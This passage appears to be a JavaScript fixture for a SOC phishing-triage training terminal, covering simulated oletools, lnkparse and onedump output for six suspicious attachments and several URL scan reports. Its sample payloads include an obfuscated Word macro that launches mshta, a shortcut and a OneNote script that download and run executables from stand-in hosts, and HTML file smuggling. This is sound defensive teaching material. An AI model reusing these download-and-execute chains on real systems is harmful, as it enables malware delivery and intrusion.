(function () {
  var CASE = '/home/analyst/case-0216';
  var ATT = CASE + '/attachments';
  var base = function (p) { return String(p || '').replace(/\/+$/, '').split('/').pop(); };
  var fileArgs = function (args) { return args.filter(function (a) { return a.charAt(0) !== '-'; }); };
  function need(ctx, name, args, usage) {
    var f = fileArgs(args)[0];
    if (!f) return { err: 'Usage: ' + usage, code: 2 };
    if (!ctx.exists(f)) return { err: name + ': ' + f + ': No such file or directory', code: 1 };
    return { file: f, b: base(f) };
  }
  function mkdirp(ctx, dir) {
    var sh = ctx.sh;
    if (!ctx.isWritable(dir)) return false;
    sh.fs.ensureDir(sh.resolve(dir), { mode: 493, owner: 'analyst', group: 'analyst', mtime: ctx.now() });
    return true;
  }

  var OLEID_A1 = [
    'oleid 0.60.1',
    '',
    'Filename: A1_Remittance_INV-55120.docm',
    '--------------------+--------------------+----------+--------------------------',
    'Indicator           |Value               |Risk      |Description',
    '--------------------+--------------------+----------+--------------------------',
    'File format         |MS Word 2007+ Macro-|info      |',
    '                    |Enabled Document    |          |',
    '                    |(.docm)             |          |',
    '--------------------+--------------------+----------+--------------------------',
    'Container format    |OpenXML             |info      |Container type',
    '--------------------+--------------------+----------+--------------------------',
    'Encrypted           |False               |none      |The file is not encrypted',
    '--------------------+--------------------+----------+--------------------------',
    'VBA Macros          |Yes, suspicious     |HIGH      |This file contains VBA',
    '                    |                    |          |macros. Suspicious',
    '                    |                    |          |keywords were found. Use',
    '                    |                    |          |olevba and mraptor for',
    '                    |                    |          |more info.',
    '--------------------+--------------------+----------+--------------------------',
    'XLM Macros          |No                  |none      |This file does not contain',
    '                    |                    |          |Excel 4/XLM macros.',
    '--------------------+--------------------+----------+--------------------------',
    'External            |0                   |none      |External relationships',
    'Relationships       |                    |          |such as remote templates,',
    '                    |                    |          |remote OLE objects, etc',
    '--------------------+--------------------+----------+--------------------------'
  ];
  var OLEID_A6 = [
    'oleid 0.60.1',
    '',
    'Filename: A6_Q1_Price_List.xlsx',
    '--------------------+--------------------+----------+--------------------------',
    'Indicator           |Value               |Risk      |Description',
    '--------------------+--------------------+----------+--------------------------',
    'File format         |MS Excel 2007+      |info      |',
    '                    |Workbook (.xlsx)    |          |',
    '--------------------+--------------------+----------+--------------------------',
    'Container format    |OpenXML             |info      |Container type',
    '--------------------+--------------------+----------+--------------------------',
    'Encrypted           |False               |none      |The file is not encrypted',
    '--------------------+--------------------+----------+--------------------------',
    'VBA Macros          |No                  |none      |This file does not contain',
    '                    |                    |          |VBA macros.',
    '--------------------+--------------------+----------+--------------------------',
    'XLM Macros          |No                  |none      |This file does not contain',
    '                    |                    |          |Excel 4/XLM macros.',
    '--------------------+--------------------+----------+--------------------------',
    'External            |0                   |none      |External relationships',
    'Relationships       |                    |          |such as remote templates,',
    '                    |                    |          |remote OLE objects, etc',
    '--------------------+--------------------+----------+--------------------------'
  ];
  var OLEVBA_A1 = [
    'olevba 0.60.2 on Python 3.11.6',
    '===============================================================================',
    'FILE: A1_Remittance_INV-55120.docm',
    'Type: OpenXML',
    '-------------------------------------------------------------------------------',
    'VBA MACRO ThisDocument.cls',
    "in file: word/vbaProject.bin - OLE stream: 'VBA/ThisDocument'",
    '- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -',
    'Private Sub Document_Open()',
    '    Dim p As String, u As String, sh As Object',
    '    p = Chr(109) & Chr(115) & Chr(104) & Chr(116) & Chr(97)',
    '    u = "http://officecdn-sync.test/r/inv.hta"',
    '    Set sh = CreateObject("WScript.Shell")',
    '    sh.Run p & " " & u, 0, False',
    'End Sub',
    '+----------+--------------------+---------------------------------------------+',
    '|Type      |Keyword             |Description                                  |',
    '+----------+--------------------+---------------------------------------------+',
    '|AutoExec  |Document_Open       |Runs when the Word or Publisher document is  |',
    '|          |                    |opened                                       |',
    '|Suspicious|WScript.Shell       |May run an executable file or a system       |',
    '|          |                    |command                                      |',
    '|Suspicious|Run                 |May run an executable file or a system       |',
    '|          |                    |command                                      |',
    '|Suspicious|CreateObject        |May create an OLE object                     |',
    '|Suspicious|Chr                 |May attempt to obfuscate specific strings    |',
    '|          |                    |(use option --deobf to deobfuscate)          |',
    '|IOC       |http://officecdn-syn|URL                                          |',
    '|          |c.test/r/inv.hta    |                                             |'
  ];
  var OLEVBA_DEOBF = [
    '|VBA string|mshta               |Chr(109) & Chr(115) & Chr(104) & Chr(116) &  |',
    '|          |                    |Chr(97)                                      |'
  ];
  var LNK = [
    'Windows Shortcut Information:',
    '   Guid: 00021401-0000-0000-C000-000000000046',
    '   Link flags: HasTargetIDList | HasLinkInfo | HasRelativePath | HasArguments | HasIconLocation | IsUnicode - (235)',
    '   File flags: FILE_ATTRIBUTE_ARCHIVE - (32)',
    '   Creation time: 2027-02-09 03:11:58+00:00',
    '   Accessed time: 2027-02-09 03:11:58+00:00',
    '   Modified time: 2027-02-09 03:11:58+00:00',
    '   File size: 289792',
    '   Icon index: 11',
    '   Windowstyle: SW_SHOWMINNOACTIVE',
    '   Hotkey: UNSET - UNSET {0x0000}',
    '',
    '   TARGETS:',
    '      Index: 78',
    '      ITEMS:',
    '         Root Folder',
    '            Sort index: My Computer',
    '         Volume Item',
    '            Data: C:\\',
    '         File entry',
    '            Primary name: Windows',
    '         File entry',
    '            Primary name: System32',
    '         File entry',
    '            Primary name: cmd.exe',
    '',
    '   LINK INFO:',
    '      Location: Local',
    '      Drive type: DRIVE_FIXED',
    '      Local base path: C:\\Windows\\System32\\cmd.exe',
    '',
    '   DATA',
    '      Relative path: ..\\..\\..\\..\\Windows\\System32\\cmd.exe',
    '      Command line arguments: /c curl -s -o %TEMP%\\InvoiceViewer.exe https://dl.cargo-docs.test/iv.exe & start "" %TEMP%\\InvoiceViewer.exe',
    '      Icon location: C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe',
    '',
    '   EXTRA',
    '      DISTRIBUTED LINK TRACKER BLOCK',
    '         Machine identifier: desktop-r7k2pq1',
    '         Droid volume identifier: 6d1f0a2c-93b4-4e7a-8c15-2b9e0f4d7a31',
    '         Droid file identifier: a0c3e5f7-1b2d-11ef-9a6b-080027' + '5c419e',
    '         MAC address: 08:00:27:5c:41:9e'
  ];

  SOC_TOOLS.registerData('terminal', 'w06-attachments', {
    title: 'Tuesday: six URLs and six attachments',
    flavor: 'bash', hostname: 'kst-sandbox-01', fqdn: 'kst-sandbox-01.lab.kestrelmfg.example', ip: '10.20.5.61', user: 'analyst',
    now: '2027-02-16 14:05:00',
    uname: { release: '5.15.0-131-generic', version: '#141-Ubuntu SMP Tue Jan 19 09:12:01 UTC 2027' },
    brief: '<p>Tuesday 2027-02-16. KST-SANDBOX-01 is the SOC\'s isolated analysis VM (a REMnux build with no route to Kestrel\'s network). The gateway exported the six attachments A1-A6 to <code>~/case-0216/attachments</code> and the six URL scan reports U1-U6 to <code>~/case-0216/urls</code>. Nothing here can be executed; examine the files with the analysis tools instead. Write anything you extract to <code>~/work</code> or <code>/tmp</code>. Use the Kestrel Decoder for anything encoded, and keep a defanged IOC list as you go.</p>',
    motd: [
      'Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-131-generic x86_64)',
      '',
      ' KST-SANDBOX-01  Isolated malware analysis VM (REMnux)  Kestrel SOC',
      ' No route to the corporate network. Evidence is read-only.',
      '',
      'Last login: Tue Feb 16 13:51:20 2027 from 10.20.5.60'
    ],
    hints: [
      { cmd: 'cd case-0216 && ls -la attachments urls', note: 'What you were given' },
      { cmd: 'sha256sum -c hashes-gateway.txt', note: 'Do the files match the gateway?' },
      { cmd: 'file attachments/*', note: 'Real file types' },
      { cmd: 'cat urls/U1.txt', note: 'A URL scan report' },
      { cmd: 'oleid attachments/A1_Remittance_INV-55120.docm', note: 'Office triage' },
      { cmd: 'pdfid attachments/A5_Purchase_Order_7781.pdf', note: 'PDF triage' }
    ],
    defaults: { owner: 'root', group: 'root', mtime: '2027-02-10 09:00' },
    writable: ['/tmp', '/home/analyst/work'],
    programs: {
      oleid: { summary: 'oletools: risk indicators of an Office file', usage: 'oleid FILE', fn: function (args, ctx) {
        var r = need(ctx, 'oleid', args, 'oleid FILE'); if (r.err) return r;
        if (/^A1_/.test(r.b)) return OLEID_A1;
        if (/^A6_/.test(r.b)) return OLEID_A6;
        return { out: ['oleid 0.60.1', '', 'Filename: ' + r.b, 'File format: unknown (not an OLE or OpenXML file). oleid only analyzes Office documents.'], code: 1 };
      } },
      olevba: { summary: 'oletools: extract and analyze VBA and XLM macros', usage: 'olevba [--deobf] [--decode] FILE', fn: function (args, ctx) {
        var r = need(ctx, 'olevba', args, 'olevba [--deobf] [--decode] FILE'); if (r.err) return r;
        var bad = args.filter(function (a) { return a.charAt(0) === '-' && ['--deobf', '--decode', '-a', '-c'].indexOf(a) < 0; });
        if (bad.length) return { err: 'olevba: option not available in this lab: ' + bad[0] + '\nSupported here: --deobf --decode -a (analysis only) -c (code only)', code: 2 };
        if (/^A1_/.test(r.b)) {
          var code = OLEVBA_A1.slice(0, 15), table = OLEVBA_A1.slice(15);
          if (args.indexOf('-c') >= 0) return code;
          var deob = args.indexOf('--deobf') >= 0 ? OLEVBA_DEOBF : [];
          var outL = (args.indexOf('-a') >= 0 ? OLEVBA_A1.slice(0, 5) : code).concat(table, deob, ['+----------+--------------------+---------------------------------------------+']);
          return outL;
        }
        if (/^A6_/.test(r.b)) return ['olevba 0.60.2 on Python 3.11.6', '===============================================================================', 'FILE: ' + r.b, 'Type: OpenXML', 'No VBA or XLM macros found.'];
        return { out: ['olevba 0.60.2 on Python 3.11.6', '===============================================================================', 'FILE: ' + r.b, 'Type: ', 'ERROR: File is not a supported file type (OLE, OpenXML, Word 2003 XML, MHTML, PPT 2007+, text).'], code: 1 };
      } },
      mraptor: { summary: 'oletools MacroRaptor: quick macro verdict from A (auto-exec), W (write) and X (execute) flags', usage: 'mraptor FILE...', fn: function (args, ctx) {
        var fa = fileArgs(args);
        if (!fa.length) return { err: 'Usage: mraptor [options] <filename> [filename2 ...]\n\nmraptor: error: no file specified', code: 2 };
        var rule = '----------+-----+----+--------------------------------------------------------';
        var out = ['MacroRaptor 0.56.2 - http://decalage.info/python/oletools', 'This is work in progress, please report issues at https://github.com/decalage2/oletools/issues', rule, 'Result    |Flags|Type|File                                                    ', rule];
        var best = { code: 0, name: 'No Macro' }, errs = [];
        fa.forEach(function (f) {
          if (!ctx.exists(f)) { errs.push('ERROR: ' + f + ': No such file or directory'); if (best.code < 2) best = { code: 2, name: 'ERROR' }; out.push('ERROR     |     |    |' + f); return; }
          var b = base(f), res, flags = '     ', type = 'OpX:', code;
          if (/^A1_/.test(b)) { res = 'SUSPICIOUS'; flags = 'A-X  '; code = 20; }
          else if (/\.(docx|docm|xlsx|xlsm|pptx|pptm|doc|xls)$/i.test(b)) { res = 'No Macro'; code = 0; }
          else { res = 'Not MS Office'; type = '?   '; code = 1; }
          if (code > best.code) best = { code: code, name: res };
          out.push((res.length >= 10 ? res : (res + '          ').slice(0, 10)) + '|' + flags + '|' + type + '|' + f);
        });
        out.push('', 'Flags: A=AutoExec, W=Write, X=Execute', 'Exit code: ' + best.code + ' - ' + best.name);
        return { out: out, err: errs.join('\n'), code: best.code };
      } },
      'mraptor.py': { alias: 'mraptor', hide: true },
      pdfid: { summary: 'Count risky PDF keywords (JavaScript, OpenAction, URI...)', usage: 'pdfid FILE', fn: function (args, ctx) {
        var r = need(ctx, 'pdfid', args, 'pdfid FILE'); if (r.err) return r;
        if (!/\.pdf$/i.test(r.b)) return { out: ['PDFiD 0.2.8 ' + r.b, ' Not a PDF document'], code: 1 };
        return ['PDFiD 0.2.8 ' + r.b, ' PDF Header: %PDF-1.7', ' obj                   12', ' endobj                12', ' stream                 3', ' endstream              3', ' xref                   1', ' trailer                1', ' startxref              1', ' /Page                  1', ' /Encrypt               0', ' /ObjStm                0', ' /JS                    0', ' /JavaScript            0', ' /AA                    0', ' /OpenAction            0', ' /AcroForm              0', ' /JBIG2Decode           0', ' /RichMedia             0', ' /Launch                0', ' /EmbeddedFile          0', ' /XFA                   0', ' /URI                   0', ' /Colors > 2^24         0'];
      } },
      'pdfid.py': { alias: 'pdfid', hide: true },
      pdfimages: { summary: 'List or extract the images inside a PDF', usage: 'pdfimages -list FILE | pdfimages -all FILE PREFIX', fn: function (args, ctx) {
        var fa = fileArgs(args);
        if (!fa.length) return { err: 'Usage: pdfimages -list FILE | pdfimages -all FILE PREFIX', code: 2 };
        if (!ctx.exists(fa[0])) return { err: 'I/O Error: Couldn\'t open file \'' + fa[0] + '\': No such file or directory.', code: 1 };
        if (!/A5_Purchase_Order_7781\.pdf$/.test(fa[0])) return { err: 'Syntax Error: Couldn\'t find trailer dictionary\nSyntax Error: Couldn\'t read xref table', code: 1 };
        if (args.indexOf('-list') >= 0) return ['page   num  type   width height color comp bpc  enc interp  object ID x-ppi y-ppi size ratio', '--------------------------------------------------------------------------------------------', '   1     0 image     400   400  gray    1   8  image  no         7  0   144   144 9.12K 5.8%'];
        var prefix = fa[1];
        if (!prefix) return { err: 'pdfimages: give an output prefix, for example: pdfimages -all ' + fa[0] + ' /tmp/po', code: 2 };
        var dir = prefix.indexOf('/') >= 0 ? prefix.replace(/\/[^\/]*$/, '') || '/' : '.';
        if (!ctx.isWritable(dir === '.' ? ctx.cwd() : dir)) return { err: 'Couldn\'t open image file \'' + prefix + '-000.png\': Permission denied (write to ~/work or /tmp)', code: 1 };
        var e = ctx.write(prefix + '-000.png', '\u0089PNG\r\n\u001a\n\u0000\u0000\u0000\rIHDR\u0000\u0000\u0001\u0090\u0000\u0000\u0001\u0090\b\u0000\u0000\u0000\u0000\u0091\u0002\u0010QRPO7781\u0000IDATx\u0001\u00ed\u00c1IEND\u00aeB\u0060\u0082', { binary: true, size: 9339, fileType: 'PNG image data, 400 x 400, 8-bit grayscale, non-interlaced', strings: ['IHDR', 'pHYs', 'IDATx', 'QRPO7781', 'IEND'], sha256: '5d0b7e3a91c4f28e6b0d13a7c95e4f20b8a6d1c3e7f90a2b4c6d8e0f1a3b5c7d' });
        if (e) return { err: 'Couldn\'t open image file \'' + prefix + '-000.png\': ' + e, code: 1 };
        return '';
      } },
      zbarimg: { summary: 'Decode QR codes and barcodes in an image', usage: 'zbarimg [--raw] IMAGE', fn: function (args, ctx) {
        var r = need(ctx, 'zbarimg', args, 'zbarimg [--raw] IMAGE'); if (r.err) return r;
        var t = ctx.readRaw(r.file) || '';
        if (t.indexOf('QRPO7781') < 0) return { err: 'scanned 0 barcode symbols from 1 images in 0.02 seconds\n\nWARNING: barcode data was not detected in some image(s)', code: 4 };
        if (args.indexOf('--raw') >= 0) return 'https://xn--kestrlmfg-k0h.example/sso/approve';
        return { out: 'QR-Code:https://xn--kestrlmfg-k0h.example/sso/approve', err: 'scanned 1 barcode symbols from 1 images in 0.03 seconds', code: 0 };
      } },
      '7z': { summary: 'List or extract archives and disk images', usage: '7z l FILE | 7z x FILE -oDIR', fn: function (args, ctx) {
        var cmd = args[0], f = args[1];
        if (!cmd || !f || ['l', 'x', 'e'].indexOf(cmd) < 0) return { err: 'Usage: 7z l FILE   (list)\n       7z x FILE -oDIR   (extract to DIR, no space after -o)', code: 7 };
        if (!ctx.exists(f)) return { err: 'ERROR: ' + f + '\nCannot find the file', code: 2 };
        var head = ['', '7-Zip 23.01 (x64) : Copyright (c) 1999-2023 Igor Pavlov : 2023-06-20', ''];
        if (!/A3_Shipping_Docs_0215\.iso$/.test(f)) return { out: head.concat(['Scanning the drive for archives:', '1 file', '', 'ERROR: ' + f + ' : Cannot open the file as archive']), code: 2 };
        if (cmd === 'l') return head.concat(['Scanning the drive for archives:', '1 file, 393216 bytes (384 KiB)', '', 'Listing archive: ' + f, '', '--', 'Path = ' + f, 'Type = Iso', 'Physical Size = 393216', 'Created = 2027-02-09 03:12:40', 'Modified = 2027-02-09 03:12:40', '', '   Date      Time    Attr         Size   Compressed  Name', '------------------- ----- ------------ ------------  ------------------------', '2027-02-09 03:12:40 .....         2105         2105  Shipping_Docs.lnk', '------------------- ----- ------------ ------------  ------------------------', '2027-02-09 03:12:40               2105         2105  1 files']);
        var o = args.filter(function (a) { return /^-o/.test(a); })[0];
        var dir = o ? o.slice(2) : ctx.cwd();
        if (!dir) return { err: 'ERROR: -o needs a folder with no space, for example -o/tmp/a3', code: 7 };
        if (!mkdirp(ctx, dir)) return { out: head.concat(['Extracting archive: ' + f]), err: 'ERROR: Can not open output file : Permission denied : ' + dir + '/Shipping_Docs.lnk\nExtract to ~/work or /tmp, for example: 7z x ' + f + ' -o/tmp/a3', code: 2 };
        var e = ctx.write(dir.replace(/\/$/, '') + '/Shipping_Docs.lnk', 'L\u0000\u0000\u0000\u0001\u0014\u0002\u0000\u0000\u0000\u0000\u0000\u00c0\u0000\u0000\u0000\u0000\u0000\u0000F\u00eb\u0000\u0000\u0000 \u0000\u0000\u0000LNKSHIPDOCS\u0000C:\\Windows\\System32\\cmd.exe\u0000desktop-r7k2pq1\u0000', { binary: true, size: 2105, fileType: 'MS Windows shortcut, Item id list present, Points to a file or directory, Has Relative path, Has command line arguments, Icon number=11, Archive, ctime=Tue Feb  9 03:11:58 2027, mtime=Tue Feb  9 03:11:58 2027, atime=Tue Feb  9 03:11:58 2027, length=289792, window=showminnoactive', strings: ['C:\\Windows\\System32\\cmd.exe', 'desktop-r7k2pq1', '1SPS', 'LNKSHIPDOCS'], sha256: '9e4b2c7f10a83d56e1f0b92c47a6d8e35f1c0b9a2d7e4f6083b5c1a9e2d47f60' });
        if (e) return { err: 'ERROR: ' + e, code: 2 };
        return head.concat(['Scanning the drive for archives:', '1 file, 393216 bytes (384 KiB)', '', 'Extracting archive: ' + f, '--', 'Path = ' + f, 'Type = Iso', '', 'Everything is Ok', '', 'Size:       2105', 'Compressed: 393216']);
      } },
      lnkparse: { summary: 'Parse a Windows shortcut (.lnk) file', usage: 'lnkparse FILE.lnk', fn: function (args, ctx) {
        var r = need(ctx, 'lnkparse', args, 'lnkparse FILE.lnk'); if (r.err) return r;
        var t = ctx.readRaw(r.file) || '';
        if (t.indexOf('LNKSHIPDOCS') < 0) return { err: 'lnkparse: ' + r.b + ': invalid header size (not a shell link file)', code: 1 };
        return LNK;
      } },
      onedump: { summary: 'List and dump objects embedded in a OneNote file', usage: 'onedump FILE | onedump -s N -d FILE', fn: function (args, ctx) {
        var r = need(ctx, 'onedump', args.filter(function (a, i) { return !(args[i - 1] === '-s'); }), 'onedump [-s N -d] FILE'); if (r.err) return r;
        if (!/\.one$/i.test(r.b)) return { err: 'onedump: ' + r.b + ': not a OneNote file (missing FileDataStoreObject GUID)', code: 1 };
        var si = args.indexOf('-s'), n = si >= 0 ? args[si + 1] : null;
        if (n == null) return ['File: ' + r.b, ' #  offset      size    start  hex       embedded file name', ' 1: 0x00002a40   72494  .PNG   89504e47  (picture)', ' 2: 0x00014ad8     945  @ech   40656368  Open_Payment.cmd', '', 'Use -s N -d to dump object N.'];
        if (n === '1') return args.indexOf('-d') >= 0 ? { err: 'onedump: object 1 is a PNG image (binary); dump it to a file with -d > /tmp/obj1.png', code: 1 } : ['1: 0x00002a40 72494 .PNG 89504e47 picture: blue button "Double-click to view the document"'];
        if (n === '2') return args.indexOf('-d') >= 0 ? ['@echo off', 'powershell -w hidden -c "iwr https://cdn-docshare.test/p.bin -OutFile $env:TEMP\\p.dll; rundll32 $env:TEMP\\p.dll,Start"', 'exit'] : ['2: 0x00014ad8 945 @ech 40656368 Open_Payment.cmd'];
        return { err: 'onedump: no object ' + n + ' (this file has objects 1 and 2)', code: 1 };
      } },
      'onedump.py': { alias: 'onedump', hide: true },
      curl: { summary: 'Disabled on the analysis VM', fn: function () { return { err: 'curl: this VM has no route to the internet. Never fetch attacker URLs from a Kestrel system; read the scan reports in ~/case-0216/urls instead.', code: 7 }; } },
      wget: { summary: 'Disabled on the analysis VM', fn: function () { return { err: 'wget: this VM has no route to the internet. Read the scan reports in ~/case-0216/urls instead.', code: 4 }; } }
    },
    fs: {
      '/etc/passwd': 'root:x:0:0:root:/root:/bin/bash\nanalyst:x:1000:1000:SOC analyst,,,:/home/analyst:/bin/bash\n',
      '/etc/group': 'root:x:0:\nanalyst:x:1000:\n',
      '/home/analyst/': { owner: 'analyst', group: 'analyst', mode: '750' },
      '/home/analyst/case-0216/': { owner: 'analyst', group: 'analyst', mode: '750', mtime: '2027-02-16 13:58' },
      '/home/analyst/case-0216/README.txt': { owner: 'analyst', group: 'analyst', mtime: '2027-02-16 13:58', lines: [
        'Case 2027-02-16: gateway exports for Tuesday triage (UTC)',
        '',
        'attachments/   A1-A6 as exported from the email gateway (read-only)',
        'urls/          U1-U6 scan reports from the isolated URL scanner (unlisted scans)',
        'hashes-gateway.txt   SHA-256 values the gateway recorded at delivery',
        '',
        'Recipients: A1 dlang, A2 kpatel, A3 nsanders, A4 tcarter, A5 mreyes, A6 mreyes',
        'Write scratch files to ~/work or /tmp.'
      ] },
      '/home/analyst/case-0216/hashes-gateway.txt': { owner: 'analyst', group: 'analyst', mtime: '2027-02-16 13:58', lines: [
        '350d77c6a2924e3848fe416ab146e26cd4b573641f3575c93119c95ca72a1c1b  attachments/A1_Remittance_INV-55120.docm',
        'cc453513aaf85b306427f0aebdc82b200b06697ebb0b7bdd3d15353992d2d26b  attachments/A2_Statement_Feb.html',
        'c7a997026da1db842041169dc523971917c2fb7059626f2b70f993643c7573d8  attachments/A3_Shipping_Docs_0215.iso',
        '32eb0aaf08fe5551b30c255d3a9f0f20b0ae2d3df6e953397dad9fe371e86912  attachments/A4_Payment_Advice.one',
        'eaf01ea41caee66c819e85cbd11c9f278484389f1def4efefae39651bec324e3  attachments/A5_Purchase_Order_7781.pdf',
        '31fa127649905bdbcb402211edb818c69b014fb6f507efef5a391c8f13777cd1  attachments/A6_Q1_Price_List.xlsx'
      ] },
      '/home/analyst/case-0216/attachments/': { owner: 'analyst', group: 'analyst', mode: '555', mtime: '2027-02-16 13:58' },
      '/home/analyst/case-0216/attachments/A1_Remittance_INV-55120.docm': { owner: 'analyst', group: 'analyst', mode: '444', mtime: '2027-02-15 13:41', size: 48213, binary: true, fileType: 'Microsoft Word 2007+', sha256: '350d77c6a2924e3848fe416ab146e26cd4b573641f3575c93119c95ca72a1c1b', md5: '6a1e0c4f9b27d3e85c0a7f1b2d4e6c98', strings: ['[Content_Types].xml', '_rels/.rels', 'word/_rels/document.xml.rels', 'word/document.xml', 'word/vbaProject.bin', 'word/_rels/vbaProject.bin.rels', 'word/vbaData.xml', 'word/styles.xml', 'docProps/core.xml', 'docProps/app.xml', 'mQ7r[Lk2', 'Ux8@n#vD'] },
      '/home/analyst/case-0216/attachments/A2_Statement_Feb.html': { owner: 'analyst', group: 'analyst', mode: '444', mtime: '2027-02-15 20:12', sha256: 'cc453513aaf85b306427f0aebdc82b200b06697ebb0b7bdd3d15353992d2d26b', lines: [
        '<!DOCTYPE html>',
        '<html><head><meta charset="utf-8"><title>First Prairie Bank - Secure Statement</title>',
        '<style>body{font-family:Segoe UI,Arial,sans-serif;color:#333;margin:40px} .logo{color:#0b4f8a;font-weight:600}</style>',
        '</head>',
        '<body onload="go()">',
        '<p class="logo">First Prairie Bank</p>',
        '<p>Loading your secure statement...</p>',
        '<script>',
        'function go() {',
        '  var d = "UEsDBBQAAAAIAA";',
        '  /* the gateway export shortened this string: the original was 212,494 characters of Base64 */',
        '  var raw = atob(d);',
        '  var buf = new Uint8Array(raw.length);',
        '  for (var i = 0; i < raw.length; i++) { buf[i] = raw.charCodeAt(i); }',
        '  var blob = new Blob([buf], {type: "application/octet-stream"});',
        '  var a = document.createElement("a");',
        '  a.href = window.URL.createObjectURL(blob);',
        '  a.download = "Statement_Feb_2027.zip";',
        '  document.body.appendChild(a);',
        '  a.click();',
        '}',
        '</script>',
        '</body></html>'
      ] },
      '/home/analyst/case-0216/attachments/A3_Shipping_Docs_0215.iso': { owner: 'analyst', group: 'analyst', mode: '444', mtime: '2027-02-15 21:30', size: 393216, binary: true, fileType: "ISO 9660 CD-ROM filesystem data 'SHIPPING_DOCS'", sha256: 'c7a997026da1db842041169dc523971917c2fb7059626f2b70f993643c7573d8', md5: 'e2b7d04c1a95f3e68b0c27d4a1f9e305', strings: ['CD001', 'LINUX                           SHIPPING_DOCS', 'GENISOIMAGE ISO 9660/HFS FILESYSTEM CREATOR', 'SHIPPING_DOCS.LNK;1', 'C:\\Windows\\System32\\cmd.exe', 'desktop-r7k2pq1'] },
      '/home/analyst/case-0216/attachments/A4_Payment_Advice.one': { owner: 'analyst', group: 'analyst', mode: '444', mtime: '2027-02-15 22:04', size: 104448, binary: true, fileType: 'data', sha256: '32eb0aaf08fe5551b30c255d3a9f0f20b0ae2d3df6e953397dad9fe371e86912', md5: '0d9c4b71e3a2f86c5b17e0a94d2c3f68', strings: ['IHDR', 'IDATx', 'IEND', '@echo off', 'powershell -w hidden -c "iwr https://cdn-docshare.test/p.bin -OutFile $env:TEMP\\p.dll; rundll32 $env:TEMP\\p.dll,Start"', 'exit'] },
      '/home/analyst/case-0216/attachments/A5_Purchase_Order_7781.pdf': { owner: 'analyst', group: 'analyst', mode: '444', mtime: '2027-02-15 15:22', size: 158771, binary: true, fileType: 'PDF document, version 1.7, 1 pages', sha256: 'eaf01ea41caee66c819e85cbd11c9f278484389f1def4efefae39651bec324e3', md5: '7b3e9a01c5d82f64e0a1b3c5d7e9f102', strings: ['%PDF-1.7', '1 0 obj', '<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Page /Parent 2 0 R /Resources 6 0 R /Contents 5 0 R >>', '<< /Length 412 /Filter /FlateDecode >>', '<< /Type /XObject /Subtype /Image /Width 400 /Height 400 /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /FlateDecode /Length 9339 >>', 'endstream', 'startxref', '%%EOF'] },
      '/home/analyst/case-0216/attachments/A6_Q1_Price_List.xlsx': { owner: 'analyst', group: 'analyst', mode: '444', mtime: '2027-02-15 16:02', size: 21876, binary: true, fileType: 'Microsoft Excel 2007+', sha256: '31fa127649905bdbcb402211edb818c69b014fb6f507efef5a391c8f13777cd1', md5: 'a4c2e6f8b0d13579e1c3a5b7d9f02468', strings: ['[Content_Types].xml', '_rels/.rels', 'xl/workbook.xml', 'xl/_rels/workbook.xml.rels', 'xl/worksheets/sheet1.xml', 'xl/sharedStrings.xml', 'xl/styles.xml', 'docProps/core.xml'] },
      '/home/analyst/case-0216/urls/': { owner: 'analyst', group: 'analyst', mode: '555', mtime: '2027-02-16 13:58' },
      '/home/analyst/case-0216/urls/U1.txt': { owner: 'analyst', group: 'analyst', mode: '444', lines: [
        'U1  (link in "Shared document: Q1 supplier scorecard", sent to mreyes)',
        'Submitted URL : hxxps://mailtrack-cdn[.]test/r/8f2k1#bXJleWVzQGtlc3RyZWxtZmcuZXhhbXBsZQ==',
        'Redirects     : 1  301  hxxps://mailtrack-cdn[.]test/r/8f2k1',
        '                2  302  hxxps://docview-share[.]test/s/Ar77',
        '                3  200  hxxps://login.kestrelmfg.example.auth-verify[.]test/common/oauth2/authorize?client=office',
        'Main IP       : 192.0.2.80   AS64500 (hosting provider)',
        'TLS cert      : CN=*.auth-verify.test, issued 2027-02-14, valid 90 days',
        'Domain created: auth-verify.test 2027-02-13',
        'Page title    : Sign in to your account',
        'Screenshot    : Microsoft sign-in page with the Kestrel Manufacturing logo and background image',
        'Requests      : 41; page HTML and scripts are fetched live from the real Microsoft sign-in service',
        'Form action   : POST /common/login (same host)',
        'Verdict       : Malicious (phishing, adversary-in-the-middle kit)'
      ] },
      '/home/analyst/case-0216/urls/U2.txt': { owner: 'analyst', group: 'analyst', mode: '444', lines: [
        'U2  (submitted by the SOC after decoding a QR code in an attachment)',
        'Submitted URL : (paste the URL you decode from the attachment)',
        'Main IP       : 192.0.2.81   AS64500',
        'Domain created: 2027-02-10',
        'Page title    : Kestrel Manufacturing - Sign In',
        'Form action   : POST /sso/post.php (same host)',
        'Verdict       : Malicious (credential harvesting)'
      ] },
      '/home/analyst/case-0216/urls/U3.txt': { owner: 'analyst', group: 'analyst', mode: '444', lines: [
        'U3  (link in "DocSafe: 2 documents waiting for your review", sent to anovak)',
        'Submitted URL : hxxps://login.microsoftonline[.]com/common/oauth2/v2.0/authorize?client_id=5f1c0c2e-7a3d-4b8e-9c61-2d0f4a9e7b13&response_type=code&redirect_uri=hxxps%3A%2F%2Fdocsafe-viewer[.]test%2Fauth%2Fcallback&scope=openid%20profile%20Mail.Read%20Files.Read.All%20offline_access',
        'Main IP       : Microsoft sign-in service',
        'Page title    : Permissions requested',
        'Screenshot    : "DocSafe Viewer (unverified) wants to: Sign you in and read your profile;',
        '                Read your mail; Read all files that you have access to;',
        '                Maintain access to data you have given it access to"',
        'Verdict       : No classification'
      ] },
      '/home/analyst/case-0216/urls/U4.txt': { owner: 'analyst', group: 'analyst', mode: '444', lines: [
        'U4  (link in "Action required: confirm your W-2 delivery", sent to 14 users)',
        'Submitted URL : hxxps://bit-short[.]test/Kq9',
        'Effective URL : hxxps://verify-human[.]test/check?id=77a1',
        'Main IP       : 198.51.100.180',
        'Page title    : Just a moment...',
        'Screenshot    : "Verify you are human" checkbox',
        'Verdict       : No classification',
        'Analyst note  : Re-run in an interactive sandbox session. After the checkbox, the page',
        '                redirected to hxxps://payroll-kestrel[.]test/login, a Kestrel-branded payroll',
        '                sign-in page on a domain created 2027-02-11.'
      ] },
      '/home/analyst/case-0216/urls/U5.txt': { owner: 'analyst', group: 'analyst', mode: '444', lines: [
        'U5  (link in "Order 7781 shipped", sent to mreyes)',
        'Submitted URL : hxxps://www.coldwaterbearings[.]example/orders/status?id=7781',
        'Redirects     : none',
        'Main IP       : 192.0.2.22',
